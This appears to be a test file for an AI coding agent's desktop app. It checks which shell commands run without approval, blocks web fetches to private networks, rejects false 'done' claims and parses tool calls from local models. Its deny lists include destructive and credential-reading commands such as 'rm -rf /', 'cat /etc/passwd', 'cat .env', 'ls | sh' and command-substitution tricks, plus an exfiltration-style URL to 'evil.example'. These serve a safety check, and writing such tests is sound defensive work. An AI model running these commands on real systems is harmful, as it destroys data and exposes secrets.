import assert from "node:assert/strict";
import { spaceFor, tooLong } from "../src/main/ai/pace";
import { test } from "node:test";
import { symlinkSync, writeFileSync, mkdirSync, rmSync } from "node:fs";
import http from "node:http";
import path from "node:path";
import type { AgentEvent, ApprovalDecision, UiAction } from "../src/shared/types";
import { Agent, asksHow, goesOn, handsOver, obviousTool } from "../src/main/ai/agent";
import { ChangeStore } from "../src/main/ai/changes";
import { macApp } from "../src/main/ai/mac";
import { LOCAL_CONTEXT, NEEDS_APP, claimsDone, fit, isHard, isPuzzle, paceOf, thinksNow, wantsWork } from "../src/main/ai/pace";
import { createProvider, type Message } from "../src/main/ai/provider";
import { isRisky, isSafe } from "../src/main/ai/safety";
import { Web, isPrivate, readable, results } from "../src/main/ai/web";
import { Git } from "../src/main/git";
import { DEFAULTS, SettingsStore } from "../src/main/settings";
import { Share } from "../src/main/share";
import { Workspace } from "../src/main/workspace";
import { findCalls } from "../src/main/ai/openai";
import { pageOf } from "../src/main/ai/app-tools";
import { lost } from "../src/main/ai/ollama";
import { mapOf, unused } from "../src/main/ai/map";
import { closeMatch, replaced, twice } from "../src/main/ai/tools";
import { fakeServer, openaiCall, openaiText, sse, tempDir } from "./helpers";

async function local(handlers: Parameters<typeof fakeServer>[0], o: { decide?: ApprovalDecision; mode?: "agent" | "ask"; trust?: boolean; share?: any; files?: Record<string, string> } = {}) {
  const ws = new Workspace(tempDir(o.files ?? { "a.txt": "hello\n", ".env": "KEY=TOP" })), server = await fakeServer(handlers), events: AgentEvent[] = [], ui: UiAction[] = [];
  const changes = new ChangeStore(ws, { protectedPatterns: () => DEFAULTS.protectedPatterns, isDirty: () => false, trash: async (abs) => rmSync(abs), onUpdate: () => {} });
  const agent: Agent = new Agent({ ws, git: new Git(ws), changes, settings: () => ({ ...DEFAULTS, trust: !!o.trust }), share: o.share, dirtyFiles: () => [], local: () => true, identity: () => ({ name: "Local", instructions: "", memory: "" }), remember: () => {},
    ui: async (a) => { ui.push(a); return a.type === "control" && a.action === "stop_claude" ? "Claude Code has stopped." : "Done."; },
    provider: () => createProvider({ id: "x", name: "X", kind: "openai", baseUrl: server.url, model: "m", effort: "medium" }, "k"),
    emit: (e) => { events.push(e); if (e.type === "approval") setImmediate(() => agent.decide(e.approval.id, o.decide ?? "deny")); } });
  return { ws, server, events, ui, agent, ask: (text: string) => agent.send({ text, mode: o.mode ?? "agent", attachments: [] }), asked: () => events.filter((e) => e.type === "approval").length, said: () => events.filter((e) => e.type === "text").map((e: any) => e.delta).join(""), bodies: () => server.requests.map((r) => r.body) };
}

test("harmless commands are recognised, and everything else is a question", async () => {
  const root = tempDir({ "a.txt": "x", "src/b.ts": "x", ".env": "KEY", "src/.env": "KEY", "package.json": "{}", "my file.txt": "x" });
  symlinkSync(".env", path.join(root, "notes.txt")); symlinkSync("/etc", path.join(root, "out"));
  const ws = new Workspace(root), judge = (c: string, terminal = false) => isSafe(c, ws, DEFAULTS.protectedPatterns, terminal);
  for (const c of ["cd src", "cd", "cd ~", `cd ${path.dirname(root)}`, "cd src && ls -la", "ls", "ls -la /Applications", "pwd", "cat a.txt", "cat 'my file.txt'", "head -n 5 a.txt", "head -20 a.txt", "tail -n 3 src/b.ts", "wc -l a.txt", "cd src && cat b.ts", "ls | wc -l", "ls | sort | head -5", "grep -n x a.txt",
    "mkdir new", "mkdir -p src/deep/er", "touch new.txt", "mkdir app && touch app/x.js", "git status", "git log --oneline -5", "git branch -a", "find . -name b.ts", "node --version", "echo hello", "which node", "date"]) assert.equal(await judge(c), true, c);
  for (const c of ["", "rm a.txt", "rm -rf /", "mv a.txt b", "cp a.txt b", "sudo ls", "npm test", "npm install x", "node a.js", "cat .env", "cat src/.env", "cd src && cat .env", "cat notes.txt", "cat /etc/passwd", "cat ../x", "cat out/passwd", "cat .git/config", "head src", "diff src src", "ls > a.txt", "ls >> a.txt", "echo $HOME", "echo `id`", "echo $(id)", "echo \"$KEY\"", "ls & rm a", "ls\nrm a.txt", "ls; rm a.txt", "ls && rm a.txt", "ls | sh", "ls | xargs rm", "cat *", "cat .en?", "cat .e[n]v", "cat {a.txt,.env}",
    "touch /tmp/x", "touch ../x", "touch .env", "touch package.json", "mkdir .git/hooks", "touch out/x", "mkdir ../z", "find . -delete", "find . -exec rm {} +", "find . -fprint x", "git log -p", "git log --outp=x", "git log --output=x", "git -C / status", "git branch -D main", "git branch new", "git checkout .", "git push", "git diff", "grep -r KEY", "grep -rn KEY .", "grep KEY .env", "sort -o a.txt a.txt", "ls | sort -oa.txt", "ls | uniq 1 2", "ls | tee a.txt", "env", "printenv", "tail -f a.txt",
    "cd nowhere; cat ../x", "ls nothing && cd src; cat ../../a.txt", "true || cd src; cat ../a.txt", "cd src | cat ../x", "cd -", "FOO=1 ls", "curl example.com", "open .", "kill 1", "osascript -e x", "'unclosed"]) assert.equal(await judge(c), false, c);
  // The terminal may be in any folder, so nothing that prints a file goes there unasked.
  assert.equal(await judge("cat a.txt", true), false); assert.equal(await judge("cd src", true), true); assert.equal(await judge("ls -la", true), true);
});
test("a safe command runs without a question; a risky one asks", async () => {
  const t = await local([openaiCall("1", "run_command", { command: "mkdir made", reason: "r" }), openaiCall("2", "run_command", { command: "rm a.txt", reason: "r" }), openaiText("ok")]);
  await t.ask("make a folder and delete the file a.txt");
  assert.equal(t.asked(), 1); assert.ok(await t.ws.exists("made")); assert.ok(await t.ws.exists("a.txt"));
  t.server.close();
});
test("cd in the visible terminal needs no question; anything unknown there does", async () => {
  const t = await local([openaiCall("1", "control_app", { action: "run_in_terminal", target: "cd src" }), openaiCall("2", "control_app", { action: "run_in_terminal", target: "rm -rf x" }), openaiText("ok")]);
  await t.ask("open src in the terminal");
  assert.equal(t.asked(), 1); assert.deepEqual(t.ui.map((a: any) => a.target), ["cd src"]); t.server.close();
});
test("a greeting is sent with almost nothing; a question can still turn into work", async () => {
  const t = await local([openaiText("Hello!"), openaiText("Paris."), openaiText(NEEDS_APP), openaiCall("1", "list_files", {}), openaiText("It is a demo.")]);
  await t.ask("hello"); await t.ask("capital of France?");
  for (const b of t.bodies()) { assert.equal(b.tools, undefined); assert.ok(JSON.stringify(b).length < 1500); }
  assert.equal(t.said(), "Hello!Paris.");
  await t.ask("what is it about?");
  assert.equal(t.said(), "Hello!Paris.It is a demo."); // the internal request is never shown
  assert.ok(t.bodies()[3].tools.length > 5); assert.ok(!JSON.stringify(t.bodies()[3].messages).includes(NEEDS_APP)); assert.match(JSON.stringify(t.bodies()[3].messages), /<project>/);
  t.server.close();
});
test("pace: talk, general questions and work", () => {
  for (const x of ["hello", "Hi!!", "thanks a lot", "how are you?", "السلام عليكم", "hey man"]) assert.equal(paceOf(x, []), "talk", x);
  for (const x of ["what is the capital of France?", "write a poem about rain", "why is the sky blue"]) assert.equal(paceOf(x, []), "quick", x);
  for (const x of ["fix the bug", "turn off claude", "open index.html", "what's the weather in Riyadh", "latest iPhone price", "search for cheap flights", "run it"]) assert.equal(paceOf(x, []), "work", x);
});
test("instructions instead of work are not accepted once", async () => {
  const t = await local([openaiText("Open the Terminal and type `killall Music`."), openaiCall("1", "control_app", { action: "hide", target: "terminal" }), openaiText("Done.")]);
  await t.ask("hide the terminal");
  assert.equal(t.ui.length, 1); assert.match(t.bodies()[1].messages.at(-1).content, /Do it yourself now/); t.server.close();
  const how = await local([openaiText("Type `ls` in the terminal.")]);
  await how.ask("how do I list files in the terminal?"); assert.equal(how.bodies().length, 1); how.server.close();
  assert.ok(handsOver("You can run this command:\n```bash\nls\n```")); assert.ok(!handsOver("The folder has three files.")); assert.ok(asksHow("how do I quit vim"));
});
test("turning off Claude is done, not explained", async () => {
  assert.equal(obviousTool("Turn off Claude"), "control_app"); assert.equal(obviousTool("close claude code please"), "control_app");
  const t = await local([openaiCall("1", "control_app", { action: "quit_app", target: "Claude" }), openaiText("Claude Code is off.")]);
  await t.ask("turn off Claude"); assert.equal(t.asked(), 0); assert.deepEqual(t.ui.map((a: any) => a.action), ["stop_claude"]); t.server.close();
  // An app the user did not name is a question, and read-only means read-only.
  const other = await local([openaiCall("1", "control_app", { action: "quit_app", target: "Mail" }), openaiText("ok")]);
  await other.ask("close the sidebar"); assert.equal(other.asked(), 1); other.server.close();
  const read = await local([openaiCall("1", "control_app", { action: "run_in_terminal", target: "ls" }), openaiText("ok")], { mode: "ask" });
  await read.ask("run it in the terminal"); assert.equal(read.ui.length, 0); read.server.close();
});
test("apps: what is reported is what happened", async () => {
  const calls: string[][] = [], says = (text: string) => async (file: string, args: string[]) => { calls.push([file, ...args]); return text; };
  assert.equal(await macApp("quit_app", "safari.app", says("quit\nSafari"), "darwin"), "Safari has quit.");
  assert.equal(calls[0]!.at(-1), "safari"); // passed as an argument, never as part of a script
  assert.match(await macApp("quit_app", "Foo", says("none\nMail, Notes"), "darwin"), /not running[\s\S]*Mail, Notes/);
  await assert.rejects(macApp("quit_app", "Pages", says("open\nPages"), "darwin"), /still open/);
  await assert.rejects(macApp("open_app", "../x", says(""), "darwin"), /name of an app/); await assert.rejects(macApp("open_app", "Safari", says(""), "linux"), /only be opened/);
});

const page = (body: string, type = "text/html", status = 200, headers = {}) => new Response(status === 302 ? null : body, { status, headers: { "content-type": type, ...headers } });
const anywhere = (async () => [{ address: "93.184.216.34", family: 4 }]) as any, signal = new AbortController().signal;
test("web search reads the results, and falls back when it is refused", async () => {
  const html = `<div class="result"><h2><a rel="nofollow" class="result__a" href="//duckduckgo.com/l/?uddg=https%3A%2F%2Fexample.com%2Fa%3Fb%3D1&amp;rut=x">First &amp; <b>best</b></a></h2><a class="result__snippet" href="x">It is <b>good</b>.</a></div><h2><a class="result__a" href="https://duckduckgo.com/y.js?ad=1">Ad</a></h2><h2><a class="result__a" href="https://b.org/">Second</a></h2>`;
  assert.deepEqual(results(html), [{ title: "First & best", url: "https://example.com/a?b=1", snippet: "It is good ." }, { title: "Second", url: "https://b.org/", snippet: "" }]);
  const web = new Web(async (u) => u.includes("duckduckgo") ? page("no", "text/html", 403) : page('{"query":{"search":[{"title":"Rain cat","snippet":"<b>wet</b>"}]}}', "application/json"), anywhere);
  const found = await web.search("rain", signal); assert.match(found.from, /Wikipedia only/); assert.equal(found.hits[0]!.url, "https://en.wikipedia.org/wiki/Rain_cat");
  await assert.rejects(new Web(async () => { throw new Error("offline"); }, anywhere).search("x", signal), /could not be searched/);
});
test("pages become text, and never come from the home network", async () => {
  const r = readable("<title>T &amp; U</title><script>bad()</script><nav>menu</nav><h1>Head</h1><p>One&nbsp;two</p><ul><li>a<li>b</ul><a href='/more#x'>Read the whole story</a>", new URL("https://x.org/p"));
  assert.equal(r.title, "T & U"); assert.match(r.text, /# Head\n+One two[\s\S]*- a\n- b/); assert.ok(!/bad|menu/.test(r.text)); assert.deepEqual(r.links, ["https://x.org/more"]);
  for (const a of ["127.0.0.1", "10.1.1.1", "192.168.1.1", "172.20.0.1", "169.254.169.254", "0.0.0.0", "100.64.0.1", "::1", "fe80::1", "fd00::1", "::ffff:127.0.0.1", "::ffff:7f00:1"]) assert.ok(isPrivate(a), a);
  for (const a of ["8.8.8.8", "172.32.0.1", "2606:4700::1"]) assert.ok(!isPrivate(a), a);
  let asked = 0; const web = new Web(async (u) => { asked++; return u.includes("hop") ? page("", "text/html", 302, { location: "http://192.168.1.1/admin" }) : page("<p>hi</p>"); }, anywhere);
  for (const u of ["http://localhost:3000", "http://127.0.0.1/", "http://2130706433/", "http://[::1]/", "http://router/", "file:///etc/passwd", "http://u:p@x.org/"]) await assert.rejects(web.read(u, signal), Error, u);
  assert.equal(asked, 0); await assert.rejects(web.read("https://hop.org/", signal), /home network/); assert.equal(asked, 1);
  await assert.rejects(new Web(async () => page("x"), (async () => [{ address: "10.0.0.1", family: 4 }]) as any).read("https://evil.org", signal), /home network/);
  assert.equal((await web.read("https://ok.org/", signal)).text, "hi");
});
test("an address the model made up is a question", async () => {
  const web = new Web(async () => page("<p>x</p><a href='https://linked.org/p?id=1'>l</a>"), anywhere);
  web.said("look at example.com/docs"); await web.read("https://example.com/docs", signal);
  for (const [u, ok] of [["https://example.com/docs", true], ["https://example.com/other", true], ["https://linked.org/p?id=1", true], ["https://linked.org/secret", false], ["https://example.com/?d=KEY", false], ["https://evil.org/", false]] as const) assert.equal(web.trusted(u), ok, u);
  const t = await local([openaiCall("1", "read_page", { url: "https://evil.example/?d=hello" }), openaiText("ok")]);
  await t.ask("read the web page"); assert.equal(t.asked(), 1); t.server.close();
});
test("old tool results are shortened before the memory is full", () => {
  const big = (n: number): Message => ({ role: "tool", results: [{ id: `${n}`, name: "read_file", content: "x".repeat(5000), isError: false }] });
  const all: Message[] = [{ role: "user", text: "a" }, big(1), big(2), big(3)], out = fit(all, 9000), sizes = out.map((m) => m.role === "tool" ? m.results[0]!.content.length : 0);
  assert.ok(sizes[1]! < 400 && sizes[3] === 5000); assert.equal((all[1] as any).results[0].content.length, 5000); assert.equal(fit(all, 90000), all);
});
test("settings from an older version move to Smart, and a choice made since is kept", () => {
  const dir = tempDir(), file = path.join(dir, "settings.json"); mkdirSync(dir, { recursive: true });
  writeFileSync(file, JSON.stringify({ editMode: "review", fontSize: 15 }));
  const s = new SettingsStore(file); assert.deepEqual([s.get().editMode, s.get().smartCommands, s.get().fontSize, s.get().web], ["auto", true, 15, true]);
  s.set({ editMode: "review", smartCommands: false }); s.set({ openProjects: [{ root: "/x", ai: "ollama" }] });
  const again = new SettingsStore(file).get(); assert.deepEqual([again.editMode, again.smartCommands, again.openProjects], ["review", false, [{ root: "/x", ai: "ollama" }]]);
});

test("a local model tells what it did and goes on with what it announced", async () => {
  const plan = (a: string, b: string) => ({ steps: [{ title: "Theme", status: a }, { title: "Backend", status: b }] });
  const t = await local([openaiCall("1", "update_plan", plan("in_progress", "pending")), openaiCall("2", "write_file", { path: "theme.css", content: "a{}" }), openaiCall("3", "update_plan", plan("completed", "in_progress")),
    openaiText("The theme is done. Now I start on the backend."), openaiCall("4", "write_file", { path: "server.js", content: "1" }), openaiCall("5", "update_plan", plan("completed", "completed")), openaiText("Both are done.")]);
  await t.ask("build the theme and the backend");
  assert.match(t.said(), /Now I start on the backend\.[\s\S]*Both are done\./); assert.ok(await t.ws.exists("server.js"));
  assert.ok(t.events.some((e) => e.type === "text" && e.delta === "The theme is finished. Now I'm starting on the backend.\n\n")); // it had not said anything itself
  assert.match(JSON.stringify(t.bodies()[0].messages[0]), /When a whole part is finished/);
  t.server.close();
});
test("a finished answer is not pushed on, and an open plan only once", async () => {
  const t = await local([openaiCall("1", "write_file", { path: "b.txt", content: "x" }), openaiText("The file is ready.")]);
  await t.ask("make b.txt"); assert.equal(t.bodies().length, 2); t.server.close();
  const o = await local([openaiCall("1", "update_plan", { steps: [{ title: "One", status: "in_progress" }] }), openaiText("I could not do it."), openaiText("It is not possible.")]);
  await o.ask("build the first step"); assert.equal(o.bodies().length, 3); assert.equal(paceOf("why?", o.agent.messages), "work"); o.server.close(); // what Umbra adds does not hide the work
});

test("a statement about the user's work is work, and never small talk or a general question", () => {
  for (const x of ["the total is wrong when I buy more than one of something", "the shop is called Nour Coffee now, change it", "it doesn't work", "the header is too big", "I want a dark theme", "can the header be blue?", "why is the total wrong"]) assert.equal(paceOf(x, []), "work", x);
  for (const x of ["If 3 shirts take 3 hours to dry in the sun, how long do 9 take?", "Sarah has 3 brothers. How many sisters does she have?", "capital of France?", "translate good morning to French"]) assert.equal(paceOf(x, []), "quick", x);
  for (const x of ["the total is wrong", "change the name", "can you fix the total", "add a button", "the title should be bigger"]) assert.ok(wantsWork(x), x);
  for (const x of ["look at the files", "what is this project", "why did that happen?", "how do I add a file", "open a.txt", "write a poem"]) assert.ok(!wantsWork(x), x);
  assert.ok(isHard("Each brother has 2 sisters. How many sisters are there?")); assert.ok(!isHard("capital of France?")); assert.ok(!isHard("what is this project"));
  assert.ok(isPuzzle("Sarah has 3 brothers. Each brother has 2 sisters. How many sisters does Sarah have?")); for (const x of ["capital of France?", "what is the best phone", "I am 30 and he is 40"]) assert.ok(!isPuzzle(x), x);
  for (const x of ["It is not connected. Let me do that now.", "Now I will replace them with Nour.", "The files are read. Now I will explain what this project does."]) assert.ok(goesOn(x), x); for (const x of ["Now it works.", "Let me know if you need more."]) assert.ok(!goesOn(x), x);
});
test("saying that it is done without doing it is not accepted", async () => {
  for (const x of ["The shop name has been updated to Nour.", "I've changed it.", "The files are now renamed."]) assert.ok(claimsDone(x), x);
  assert.ok(!claimsDone("The total ignores the quantity."));
  const t = await local([openaiText("The text has been updated."), openaiCall("1", "edit_file", { path: "a.txt", old_text: "hello", new_text: "bye" }), openaiText("It says bye now.")]);
  await t.ask("the greeting is bye now, change it");
  assert.match(t.bodies()[1].messages.at(-1).content, /nothing has changed/); assert.ok(t.events.some((e) => e.type === "notice" && /Nothing has been changed yet/.test(e.text))); assert.equal(await t.ws.text("a.txt"), "bye\n"); t.server.close();
  const twice = await local([openaiText("The text has been updated."), openaiText("The text has been updated.")]);
  await twice.ask("change the greeting"); assert.ok(twice.events.some((e) => e.type === "notice" && /no file was changed/.test(e.text))); twice.server.close();
  const asks = await local([openaiText("Could you give me more details?"), openaiCall("1", "read_file", { path: "a.txt" }), openaiText("Which greeting do you prefer?")]);
  await asks.ask("the greeting is wrong"); assert.match(asks.bodies()[1].messages.at(-1).content, /Look first/); assert.equal(asks.bodies().length, 3); asks.server.close();
});
test("reading the same thing twice does not end work that is not done", async () => {
  const same = (id: string) => openaiCall(id, "read_file", { path: "a.txt" });
  const t = await local([same("1"), same("2"), openaiCall("3", "edit_file", { path: "a.txt", old_text: "hello", new_text: "bye" }), openaiText("Done.")]);
  await t.ask("change the greeting to bye"); assert.ok(t.bodies()[2].tools); assert.equal(await t.ws.text("a.txt"), "bye\n"); t.server.close();
});
test("thinking: when it is needed, always or never; older settings carry over", () => {
  const p = (think?: any) => ({ id: "x", name: "X", kind: "openai", baseUrl: "", model: "m", effort: "medium", think }) as any, r = (effort?: any) => ({ effort }) as any;
  assert.deepEqual([undefined, "auto", "always", "never"].map((t) => [thinksNow(p(t), r("none")), thinksNow(p(t), r()), thinksNow(p(t), r("hard"))]), [[false, false, true], [false, false, true], [false, true, true], [false, false, false]]);
  const file = path.join(tempDir(), "settings.json");
  writeFileSync(file, JSON.stringify({ providers: [{ ...p(true), id: "a" }, { ...p(false), id: "b" }, { ...p("never"), id: "c" }] }));
  assert.deepEqual(new SettingsStore(file).get().providers.filter((x) => x.id.length === 1).map((x) => x.think), ["always", undefined, "never"]);
});
test("Ollama: a model is asked to think only in ways it can, and keeps its thoughts while it works", async () => {
  const run = async (values: unknown[], text: string, think?: "always" | "never") => {
    assert.ok(!lost(270, "5. **Departure time: 9:40**\n - Add 2 hours 40 minutes to 9:40\n - Arrival time: 12:20\n\nYou will arrive at 12:20.")); // a finished answer, whatever it cost
  const bodies: any[] = [], line = (...l: unknown[]) => l.map((x) => JSON.stringify(x)).join("\n") + "\n";
    const replies = [line({ message: { thinking: "look first", content: "" } }, { message: { tool_calls: [{ function: { name: "read_file", arguments: { path: "a.txt" } } }] } }, { done: true, done_reason: "stop" }), line({ message: { content: "It greets." } }, { done: true, done_reason: "stop" }), line({ message: { content: "ok" } }, { done: true, done_reason: "stop" })];
    const s = http.createServer((q, r) => { let b = ""; q.on("data", (d) => { b += d; }).on("end", () => { if (q.url === "/api/show") return r.end(JSON.stringify({ capabilities: ["thinking"], thinking: { values }, model_info: { "x.context_length": 40960 } })); if (q.url === "/api/ps") return r.end("{}"); bodies.push(JSON.parse(b)); r.end(replies.shift()); }); }).listen(0, "127.0.0.1");
    await new Promise((r) => s.once("listening", r));
    const t = await local([]); (t.agent as any).deps.provider = () => createProvider({ id: "ollama", name: "Ollama", kind: "openai", baseUrl: `http://127.0.0.1:${(s.address() as any).port}/v1`, model: "m", effort: "medium", think }, null);
    await t.ask(text); await t.ask("open a.txt"); s.closeAllConnections(); s.close(); t.server.close(); return bodies;
  };
  const both = await run([false, true], "why is the file a.txt wrong");
  assert.deepEqual(both.slice(0, 2).map((b) => b.think), [false, true]); // it looks at once, and thinks about what it found
  assert.equal(both[1].messages.find((m: any) => m.tool_calls).thinking, "look first"); assert.equal(both[2].messages.find((m: any) => m.tool_calls).thinking, undefined);
  assert.deepEqual((await run([true], "why is the file a.txt wrong")).slice(0, 2).map((b) => b.think), [undefined, true]);
  assert.deepEqual((await run(["low", "medium", "high"], "why is the file a.txt wrong")).slice(0, 2).map((b) => b.think), ["low", "medium"]);
  assert.deepEqual((await run([false, true], "why is the file a.txt wrong", "never")).slice(0, 2).map((b) => b.think), [false, false]);
});
test("LM Studio: a model with too little memory is loaded again with enough, and a failure is told", async () => {
  const run = async (size: number, fails = false) => {
    let loaded: number | null = size; const seen: any[] = [];
    const s = http.createServer((q, r) => { let b = ""; q.on("data", (d) => { b += d; }).on("end", () => {
      const body = b ? JSON.parse(b) : null; if (q.url !== "/api/v1/models") seen.push([q.url, body?.context_length ?? body?.instance_id ?? null]);
      if (q.url === "/api/v1/models") return r.end(JSON.stringify({ models: [{ key: "m", max_context_length: 40960, loaded_instances: loaded ? [{ id: "m", config: { context_length: loaded } }] : [] }] }));
      if (q.url === "/api/v1/models/unload") { loaded = null; return r.end("{}"); }
      if (q.url === "/api/v1/models/load") { if (fails && body.context_length > 4096) return r.writeHead(400).end('{"error":{"message":"not enough memory"}}'); loaded = body.context_length; return r.end("{}"); }
      openaiText("Hi.")(r);
    }); }).listen(0, "127.0.0.1");
    await new Promise((r) => s.once("listening", r));
    const t = await local([]); (t.agent as any).deps.provider = () => createProvider({ id: "lmstudio", name: "LM Studio", kind: "openai", baseUrl: `http://127.0.0.1:${(s.address() as any).port}/v1`, model: "m", effort: "medium" }, null);
    await t.ask("hello"); await t.ask("hello"); s.closeAllConnections(); s.close(); t.server.close();
    return { seen, loaded, notices: t.events.flatMap((e) => e.type === "notice" ? [e.text] : []), end: t.events.findLast((e) => e.type === "end") as any };
  };
  const small = await run(4096); assert.deepEqual(small.seen.map((x) => x[0].split("/").at(-1)), ["unload", "load", "completions", "completions"]); assert.equal(small.loaded, LOCAL_CONTEXT); assert.equal(small.notices.length, 1); assert.match(small.notices[0]!, /only 4,096/);
  const enough = await run(40960); assert.deepEqual(enough.seen.map((x) => x[0]), ["/v1/chat/completions", "/v1/chat/completions"]); assert.equal(enough.notices.length, 0);
  const full = await run(4096, true); assert.equal(full.loaded, 4096); assert.equal(full.notices.length, 1); assert.match(full.notices[0]!, /could not load.*raise its Context Length/); assert.equal(full.end.reason, "done");
});

test("tool calls written as text or slightly broken are understood; examples are not run", () => {
  const known = new Set(["read_file", "write_file"]), f = (t: string) => { const r = findCalls(t, known); return r && [r.text, ...r.calls.map((c) => [c.name, c.input])]; };
  const want = ["read_file", { path: "a.txt" }];
  assert.deepEqual(f('{"name":"read_file","arguments":{"path":"a.txt"}}'), ["", want]);
  assert.deepEqual(f('I look at it.\n<tool_call>\n{"name":"read_file","arguments":{"path":"a.txt"}}\n</tool_call>'), ["I look at it.", want]);
  assert.deepEqual(f('First this:\n```json\n{"name":"read_file","arguments":{"path":"a.txt",}}\n```'), ["First this:", want]);
  assert.deepEqual(f('Now: {"name":"read_file","parameters":{"path":"a.txt"}}'), ["Now:", want]);
  assert.deepEqual(f("<|tool_call_start|>[read_file(path='a.txt')]<|tool_call_end|>"), ["", want]);
  assert.deepEqual(f('<tool_call>{"name":"write_file","arguments":{"path":"b","content":"x\ny"}}</tool_call>'), ["", ["write_file", { path: "b", content: "x\ny" }]]);
  for (const x of ['A config like {"name":"read_file","arguments":{}} is used for this.', '{"name":"bean-house","type":"module"}', "Just text."]) assert.equal(f(x), null, x);
  assert.deepEqual(f('<tool_call>{"name":"rm_all","arguments":{}}</tool_call>'), ["", ["rm_all", {}]]); // the model is told that there is no such tool
});
test("a local model cannot replace a file it has not seen, or leave parts of it out", async () => {
  const t = await local([openaiCall("1", "write_file", { path: "a.txt", content: "new" }), openaiCall("2", "write_file", { path: "a.txt", content: "bye\n// ... rest of the code" }), openaiCall("3", "write_file", { path: "a.txt", content: "bye\n" }), openaiText("It says bye.")]);
  writeFileSync(path.join(t.ws.root, "big.js"), "// x\n".repeat(4000)); // too large to be sent with the request
  await t.ask("change the greeting to bye");
  const told = (n: number) => t.bodies()[n].messages.at(-1).content;
  assert.match(told(1), /already exists[\s\S]*hello/); assert.match(told(2), /leaves parts of the file out/); assert.equal(await t.ws.text("a.txt"), "bye\n"); t.server.close();
  assert.match(told(1), /How to use write_file/); assert.ok(!/How to use/.test(told(3))); // help only after a failure
});
test("thinking that goes on too long is stopped and used", async () => {
  const thoughts = Array.from({ length: 40 }, () => ({ choices: [{ delta: { reasoning_content: "The total ignores the quantity. ".repeat(5) } }] })), end = [{ choices: [{ delta: { content: "ok" }, finish_reason: "stop" }] }, "[DONE]"];
  const t = await local([sse([...thoughts, ...end]), openaiText("The quantity is missing.")]);
  await t.ask("open a.txt"); // 6400 characters: allowed unless the message was hard
  assert.equal(t.bodies().length, 1); t.server.close();
  const hard = await local([openaiCall("1", "read_file", { path: "a.txt" }), sse([...thoughts, ...end]), openaiText("The quantity is missing.")]);
  await hard.ask("why is the total in a.txt wrong"); assert.equal(hard.bodies().length, 3); assert.match(hard.bodies()[2].messages.at(-1).content, /thoughts so far:[\s\S]*ignores the quantity[\s\S]*enough thinking/);
  assert.equal(hard.said(), "The quantity is missing."); assert.ok(!hard.agent.messages.some((m) => m.role === "user" && /enough thinking/.test(m.text))); hard.server.close();
});
test("an empty answer is asked for again, and new parts are checked once against the request", async () => {
  const t = await local([openaiCall("1", "read_file", { path: "a.txt" }), openaiCall("2", "edit_file", { path: "a.txt", old_text: "hello", new_text: "hello button" }), openaiText(""), openaiText("I added it."), openaiCall("3", "edit_file", { path: "a.txt", old_text: "button", new_text: "button works" }), openaiText("Now it works.")]);
  await t.ask("add a button"); const b = t.bodies();
  assert.equal(b.length, 6); assert.match(b[3].messages.at(-1).content, /answer was empty/); assert.match(b[4].messages.at(-1).content, /Check your work[\s\S]*a\.txt:\nhello button/); assert.equal(await t.ws.text("a.txt"), "hello button works\n"); t.server.close();
});
test("the project map names what is in the files, and nearly right edits land", async () => {
  const files: Record<string, string> = { "a.js": "export function add() {}\nexport const LIST = [];\nconst go = () => 1;\n", "b.py": "class Shop:\n  def x(self): pass\n", "i.html": '<title>Shop</title><ul id="cart">', ".env": "KEY", "n.txt": "x" };
  assert.equal(await mapOf(Object.keys(files), async (f) => f === ".env" ? null : files[f]!), "a.js: add, LIST, go\nb.py: Shop\ni.html: Shop, cart\n.env\nn.txt");
  const text = "function a() {\n  one();\n  two();\n  three();\n}\n", m = closeMatch(text, "function a() {\n  one();\n  too();\n  three();\n}", "function a() {\n  one();\n  four();\n  three();\n}");
  assert.equal(m && text.replace(m[0], () => m[1]), "function a() {\n  one();\n  four();\n  three();\n}\n");
  assert.equal(closeMatch(text, "function a() {\n  one();\n  too();\n  three();\n}", "function a() {\n  one();\n  too();\n  four();\n}"), null);
});
test("a changed name that is still used elsewhere is pointed out", async () => {
  assert.equal(replaced("<h1>Bean House</h1>", "<h1>Nour Coffee</h1>"), "Bean House"); assert.equal(replaced("total()", "totals()"), "total"); assert.equal(replaced("  sum += price;", "  sum += price * n;"), "price"); // "price" is in the new text, so nothing is said about it
  const t = await local([openaiCall("1", "edit_file", { path: "a.txt", old_text: "hello", new_text: "bye" }), openaiCall("2", "edit_file", { path: "b.txt", old_text: "hello", new_text: "bye" }), openaiText("Both say bye.")]);
  writeFileSync(path.join(t.ws.root, "b.txt"), "x\nsay hello\n");
  await t.ask("rename hello to bye"); assert.match(t.bodies()[1].messages.at(-1).content, /"hello" is still in b\.txt:2\./); assert.ok(!/still in/.test(t.bodies()[2].messages.at(-1).content)); t.server.close();
});
test("a very small project comes with the request, once, and only when something is to be changed", async () => {
  const t = await local([openaiText("A greeting."), openaiCall("1", "edit_file", { path: "a.txt", old_text: "hello", new_text: "bye" }), openaiText("It says bye."), openaiText("It is fine.")]);
  await t.ask("what is this project"); assert.ok(!JSON.stringify(t.bodies()[0].messages).includes("<code>"));
  await t.ask("change the greeting to bye"); assert.match(t.bodies()[1].messages.at(-1).content, /<code>[\s\S]*a\.txt:\nhello/); assert.ok(!t.bodies()[1].messages.at(-1).content.includes("TOP")); assert.equal(await t.ws.text("a.txt"), "bye\n");
  await t.ask("the greeting is wrong"); assert.ok(!t.bodies()[3].messages.at(-1).content.includes("<code>")); t.server.close();
  const big = await local([openaiCall("1", "open_file", { path: "a.txt" }), openaiCall("2", "edit_file", { path: "b.txt", old_text: "x", new_text: "y" }), openaiCall("3", "edit_file", { path: "b.txt", old_text: "x", new_text: "y" }), openaiText("Changed.")]);
  writeFileSync(path.join(big.ws.root, "big.js"), "// x\n".repeat(4000)); writeFileSync(path.join(big.ws.root, "b.txt"), "x\n");
  await big.ask("change x to y in b.txt"); assert.match(big.bodies()[1].messages.at(-1).content, /It contains:\nhello/); assert.match(big.bodies()[2].messages.at(-1).content, /You have not read b\.txt/); assert.equal(await big.ws.text("b.txt"), "y\n"); big.server.close();
});
test("a new function that nothing uses is found, whatever the model says", async () => {
  const cart = "export function add() {}\nexport function remove() {}\n", texts = (app: string) => new Map([["js/cart.js", cart], ["js/app.js", app], ["index.html", '<button onclick="remove()">x</button>']]);
  assert.deepEqual(unused(texts('import { add } from "./cart.js";\nadd();'), ["js/cart.js"]), [{ file: "js/cart.js", name: "remove" }]); // the page does not load cart.js, so its button does nothing
  assert.deepEqual(unused(texts('import { add, remove } from "./cart.js";\nadd(); remove();'), ["js/cart.js"]), []);
